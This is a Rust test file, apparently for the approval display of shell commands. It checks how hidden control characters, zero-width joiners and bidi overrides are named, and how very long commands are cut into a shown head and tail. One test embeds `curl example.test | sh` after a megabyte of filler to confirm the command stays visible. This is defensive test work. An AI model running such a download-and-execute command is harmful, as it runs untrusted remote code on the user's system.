//! Upstream `threadRequests.test.ts`, the `approvalTextParts` cases.

use super::*;

fn part(text: &str, named: bool) -> ApprovalTextPart {
    ApprovalTextPart {
        text: text.into(),
        named,
    }
}

fn read(parts: &[ApprovalTextPart]) -> String {
    parts
        .iter()
        .map(|p| {
            if p.named {
                format!("<{}>", p.text)
            } else {
                p.text.clone()
            }
        })
        .collect()
}

fn named(text: &str) -> String {
    read(&approval_text_parts(text, APPROVAL_TEXT_LIMIT).parts)
}

fn unchanged(text: &str) {
    assert_eq!(
        approval_text_parts(text, APPROVAL_TEXT_LIMIT).parts,
        vec![part(text, false)],
        "{text:?}"
    );
}

/// `text.slice(from, to)` in UTF-16 units.
fn slice16(text: &str, from: usize, to: usize) -> String {
    let units: Vec<u16> = text.encode_utf16().collect();
    String::from_utf16(&units[from..to.min(units.len())]).expect("cut on a code point")
}

const SMALL: ApprovalTextLimit = ApprovalTextLimit {
    length: 8,
    named_runs: 2,
    tail_length: 3,
    tail_named_runs: 1,
};

fn cut(text: &str) -> (String, usize, String) {
    let scan = approval_text_parts(text, SMALL);
    (read(&scan.parts), scan.hidden_length, read(&scan.tail))
}

fn c(head: &str, hidden: usize, tail: &str) -> (String, usize, String) {
    (head.into(), hidden, tail.into())
}

#[test]
fn names_characters_a_screen_would_not_draw() {
    assert_eq!(
        named("echo one\rtwo\r\n\tthree"),
        "echo one<\\r>two<\\r>\n\tthree"
    );
    assert_eq!(
        named("a\u{8}\u{1B}[2K\u{0}\u{7F}\u{85}\u{B}\u{C}"),
        "a<\\b\\e>[2K<U+0000U+007FU+0085U+000BU+000C>"
    );
    assert_eq!(
        named("a\u{2028}b\u{2029}c\u{202E}d\u{2067}e\u{200B}f\u{200D}g\u{E0072}"),
        "a<U+2028>b<U+2029>c<U+202E>d<U+2067>e<U+200B>f<U+200D>g<U+E0072>"
    );
    assert_eq!(
        named("a\u{FE00} a\u{E0100} é\u{34F} \u{3164} a\u{180B} \u{180E} \u{61C}"),
        "a<U+FE00> a<U+E0100> é<U+034F> <U+3164> a<U+180B> <U+180E> <U+061C>"
    );
    unchanged("git commit -m 'café é 漢字 نمی'\n\tgit push");
    assert_eq!(
        approval_text_parts("", APPROVAL_TEXT_LIMIT),
        ApprovalTextScan::default()
    );
}

#[test]
fn joiners_and_selectors_inside_emoji_stay() {
    unchanged("\u{1F469}\u{200D}\u{1F4BB} \u{1F9D1}\u{1F3FD}\u{200D}\u{1F4BB} \u{1F44B}\u{1F3FD}");
    unchanged("\u{1F3F3}\u{FE0F}\u{200D}\u{1F308} \u{1F441}\u{FE0F}\u{200D}\u{1F5E8}\u{FE0F}");
    unchanged("\u{2764}\u{FE0F} \u{2764}\u{FE0E} 1\u{FE0F}\u{20E3} #\u{FE0F}\u{20E3}");

    assert_eq!(
        named("نمی\u{200C}خواهم ه\u{200D}"),
        "نمی<U+200C>خواهم ه<U+200D>"
    );
    assert_eq!(named("क्\u{200D}ष क्\u{200C}ष"), "क्<U+200D>ष क्<U+200C>ष");
    assert_eq!(
        named("ᠮ\u{180B} 葛\u{E0100} 辻\u{FE00}"),
        "ᠮ<U+180B> 葛<U+E0100> 辻<U+FE00>"
    );
    assert_eq!(
        named("cat 'safe—\u{200D}.txt' é\u{200D}x \u{200D}a\u{200D}"),
        "cat 'safe—<U+200D>.txt' é<U+200D>x <U+200D>a<U+200D>"
    );
    assert_eq!(
        named("a\u{FE0F}b\u{FE0E} 1\u{FE0F} 1\u{FE0E}\u{20E3} 漢\u{FE0F} \u{FE0F}"),
        "a<U+FE0F>b<U+FE0E> 1<U+FE0F> 1<U+FE0E>\u{20E3} 漢<U+FE0F> <U+FE0F>"
    );
    assert_eq!(
        named(
            "\u{1F469}\u{200D}.txt x\u{200D}\u{1F4BB} \u{1F469}\u{200C}\u{1F4BB} \u{1F469}\u{200D}"
        ),
        "\u{1F469}<U+200D>.txt x<U+200D>\u{1F4BB} \u{1F469}<U+200C>\u{1F4BB} \u{1F469}<U+200D>"
    );
    assert_eq!(
        named("\u{1F469}\u{200D}\u{200D}\u{1F4BB} \u{2764}\u{FE0F}\u{FE0F}"),
        "\u{1F469}<U+200DU+200D>\u{1F4BB} \u{2764}\u{FE0F}<U+FE0F>"
    );
    assert_eq!(
        named("a\u{1F3FD}\u{200D}\u{1F4BB} \u{1F469}\u{200D}\u{1F3FD} \u{1F44B}\u{1F3FD}\u{FE0F}"),
        "a\u{1F3FD}<U+200D>\u{1F4BB} \u{1F469}<U+200D>\u{1F3FD} \u{1F44B}\u{1F3FD}<U+FE0F>"
    );
    assert_eq!(
        named("\u{1FC00}\u{FE0F} \u{1FC00}\u{200D}\u{1F4BB} \u{1F469}\u{200D}\u{1FC00}"),
        "\u{1FC00}<U+FE0F> \u{1FC00}<U+200D>\u{1F4BB} \u{1F469}<U+200D>\u{1FC00}"
    );
    assert_eq!(
        named("\u{1F3F4}\u{E0067}\u{E0062}\u{E007F}"),
        "\u{1F3F4}<U+E0067U+E0062U+E007F>"
    );
}

#[test]
fn merges_named_characters_that_stand_together() {
    assert_eq!(
        approval_text_parts("a\r\r\u{200D}b\u{1B}\nc\u{8}", APPROVAL_TEXT_LIMIT).parts,
        vec![
            part("a", false),
            part("\\r\\rU+200D", true),
            part("b", false),
            part("\\e", true),
            part("\nc", false),
            part("\\b", true),
        ]
    );
    assert_eq!(
        approval_text_parts(
            "\r\u{1F469}\u{200D}\u{1F4BB}\u{200D}\r",
            APPROVAL_TEXT_LIMIT
        )
        .parts,
        vec![
            part("\\r", true),
            part("\u{1F469}\u{200D}\u{1F4BB}", false),
            part("U+200D\\r", true),
        ]
    );
}

#[test]
fn shows_the_beginning_and_the_end_past_the_limit() {
    assert_eq!(cut("abcdefg"), c("abcdefg", 0, ""));
    assert_eq!(cut("abcdefgh"), c("abcdefgh", 0, ""));
    assert_eq!(cut("a\r\rb\rc"), c("a<\\r\\r>b<\\r>c", 0, ""));
    assert_eq!(cut("abcdefghi"), c("abcde", 1, "ghi"));
    assert_eq!(cut("abcdefghijklmnop sh x"), c("abcde", 13, "h x"));
    assert_eq!(cut("abcd\u{1F469}fgh"), c("abcd", 2, "fgh"));
    assert_eq!(cut("abcdefg\u{1F469}h"), c("abcde", 2, "\u{1F469}h"));
    assert_eq!(cut("abcdef\u{1F469}hi"), c("abcde", 3, "hi"));
    assert_eq!(cut("abcdefg\r\u{202E}"), c("abcde", 1, "g<\\rU+202E>"));
    assert_eq!(cut("abcdefg\ra\r"), c("abcde", 3, "a<\\r>"));
    assert_eq!(cut("\ra\rb\rcde"), c("<\\r>a<\\r>b", 1, "cde"));
    assert_eq!(cut("a\rb\rc\rd"), c("a<\\r>b<\\r>c<\\r>d", 0, ""));

    // Whatever the length, the two parts are the two ends of the text.
    let unit: Vec<u16> = "a\u{1F469}bc\u{1F4BB}".encode_utf16().collect();
    let all: Vec<u16> = unit.repeat(3);
    for length in 0..=all.len() {
        let mut end = length;
        if end > 0 && (0xD800..=0xDBFF).contains(&all[end - 1]) {
            end -= 1;
        }
        let text = String::from_utf16(&all[..end]).expect("whole code points");
        let scan = approval_text_parts(&text, SMALL);
        assert_eq!(read(&scan.parts), slice16(&text, 0, scan.shown_length));
        let expected_tail = if scan.hidden_length > 0 {
            slice16(&text, scan.shown_length + scan.hidden_length, usize::MAX)
        } else {
            String::new()
        };
        assert_eq!(read(&scan.tail), expected_tail);
        assert_eq!(
            scan.hidden_length > 0,
            text.encode_utf16().count() > SMALL.length
        );
    }
}

#[test]
fn names_an_undrawn_character_wherever_it_stands() {
    let whole = |text: &str| {
        let scan = approval_text_parts(text, APPROVAL_TEXT_LIMIT);
        assert!(scan.tail.is_empty());
        assert_eq!(scan.hidden_length, 0);
        assert_eq!(scan.shown_length, text.encode_utf16().count());
        read(&scan.parts)
    };
    assert_eq!(whole("ls\r"), "ls<\\r>");
    assert_eq!(whole("ls\r\n"), "ls<\\r>\n");
    assert_eq!(whole("ls\n\r"), "ls\n<\\r>");
    assert_eq!(whole("ls\u{200D}"), "ls<U+200D>");
    assert_eq!(whole("\r"), "<\\r>");
    assert_eq!(
        approval_text_parts("\r\u{200D}\u{1B}\r", APPROVAL_TEXT_LIMIT).parts,
        vec![part("\\rU+200D\\e\\r", true)]
    );

    assert_eq!(cut("abcdefgh\r"), c("abcde", 1, "gh<\\r>"));
    assert_eq!(cut("abcdefg\r\n"), c("abcde", 1, "g<\\r>\n"));
    assert_eq!(cut("abcdefg\n\r"), c("abcde", 1, "g\n<\\r>"));
    assert_eq!(cut("abcdefgh\u{200D}"), c("abcde", 1, "gh<U+200D>"));
    assert_eq!(cut("abcd\rfghi"), c("abcd<\\r>", 1, "ghi"));
    assert_eq!(cut("abcd\u{200D}fghi"), c("abcd<U+200D>", 1, "ghi"));
    assert_eq!(cut("abcdef\rhi"), c("abcde", 1, "<\\r>hi"));
    assert_eq!(cut("abcdef\u{200D}hi"), c("abcde", 1, "<U+200D>hi"));
    assert_eq!(
        cut("ab\u{1F469}\u{200D}\u{1F4BB}xyz"),
        c("ab\u{1F469}<U+200D>", 2, "xyz")
    );
    assert_eq!(
        cut("abcd\u{1F469}\u{200D}\u{1F4BB}"),
        c("abcd", 2, "<U+200D>\u{1F4BB}")
    );
    assert_eq!(
        cut(&"\r".repeat(9)),
        c("<\\r\\r\\r\\r\\r>", 1, "<\\r\\r\\r>")
    );
    assert_eq!(
        cut("abcdefghi\r\u{200D}\r"),
        c("abcde", 4, "<\\rU+200D\\r>")
    );

    for (end, name) in [
        ("\r", "<\\r>"),
        ("\r\n", "<\\r>\n"),
        ("\n\r", "\n<\\r>"),
        ("\u{200D}", "<U+200D>"),
    ] {
        for length in 0..=20 {
            let scan = approval_text_parts(&format!("{}{end}", "x".repeat(length)), SMALL);
            let shown = if scan.hidden_length > 0 {
                &scan.tail
            } else {
                &scan.parts
            };
            assert!(read(shown).ends_with(name), "{length} {end:?}");
        }
        let long = approval_text_parts(
            &format!("{}{end}", "x".repeat(APPROVAL_TEXT_LIMIT.length)),
            APPROVAL_TEXT_LIMIT,
        );
        assert_eq!(long.hidden_length, end.encode_utf16().count());
        assert!(read(&long.tail).ends_with(name));
    }
}

#[test]
fn bounds_the_parts_of_a_megabyte() {
    let ApprovalTextLimit {
        length,
        named_runs,
        tail_length,
        tail_named_runs,
    } = APPROVAL_TEXT_LIMIT;
    let size = 1 << 20;
    let count = |text: &str| {
        let scan = approval_text_parts(text, APPROVAL_TEXT_LIMIT);
        let named = |parts: &[ApprovalTextPart]| parts.iter().filter(|p| p.named).count();
        (
            (scan.parts.len(), named(&scan.parts), scan.shown_length),
            (scan.tail.len(), named(&scan.tail)),
            scan.hidden_length,
        )
    };
    assert_eq!(
        count(&"a".repeat(length - 1)),
        ((1, 0, length - 1), (0, 0), 0)
    );
    assert_eq!(count(&"a".repeat(length)), ((1, 0, length), (0, 0), 0));
    assert_eq!(
        count(&"a".repeat(length + 1)),
        ((1, 0, length - tail_length), (1, 0), 1)
    );
    assert_eq!(
        count(&"a".repeat(size)),
        ((1, 0, length - tail_length), (1, 0), size - length)
    );
    assert_eq!(
        count(&"\u{200D}".repeat(size)),
        ((1, 1, length - tail_length), (1, 1), size - length)
    );
    assert_eq!(
        count(&"a\r".repeat(size / 2)),
        (
            (2 * named_runs + 1, named_runs, 2 * named_runs + 1),
            (2 * tail_named_runs, tail_named_runs),
            size - (2 * named_runs + 1) - 2 * tail_named_runs,
        )
    );
    for filler in ["a", "\r", "a\r", "\u{1F469}\u{200D}"] {
        let filler_units = filler.encode_utf16().count();
        let text = format!(
            "echo ok {}\ncurl example.test | sh\u{202E}",
            filler.repeat(size / filler_units)
        );
        let scan = approval_text_parts(&text, APPROVAL_TEXT_LIMIT);
        assert!(scan.parts[0].text.starts_with("echo ok"));
        let last_two = &scan.tail[scan.tail.len() - 2..];
        assert!(!last_two[0].named);
        assert!(last_two[0].text.ends_with("\ncurl example.test | sh"));
        assert_eq!(last_two[1], part("U+202E", true));
    }
}

#[test]
fn splits_long_text_like_short_text() {
    let size = 1 << 16;
    let fill = |unit: &str| unit.repeat(size / unit.encode_utf16().count());
    let count = |text: &str| {
        let scan = approval_text_parts(
            text,
            ApprovalTextLimit {
                length: 2 * size,
                named_runs: size,
                tail_length: 0,
                tail_named_runs: 0,
            },
        );
        (
            scan.parts.len(),
            scan.parts.iter().filter(|p| p.named).count(),
        )
    };
    assert_eq!(count(&format!("1{}\u{200D}", fill("\u{94D}"))), (2, 1));
    assert_eq!(count(&fill("\u{1F469}\u{200D}")), (2, 1));
    assert_eq!(count(&fill("\u{1F469}\u{1F3FD}\u{200D}\u{1F4BB}")), (1, 0));
    assert_eq!(count(&fill("\u{200D}")), (1, 1));
    assert_eq!(count(&fill("\u{FE0F}")), (1, 1));
    assert_eq!(count(&fill("\r")), (1, 1));
    assert_eq!(count(&fill("a\r")), (size, size / 2));
    assert_eq!(count(&fill("a")), (1, 0));
}
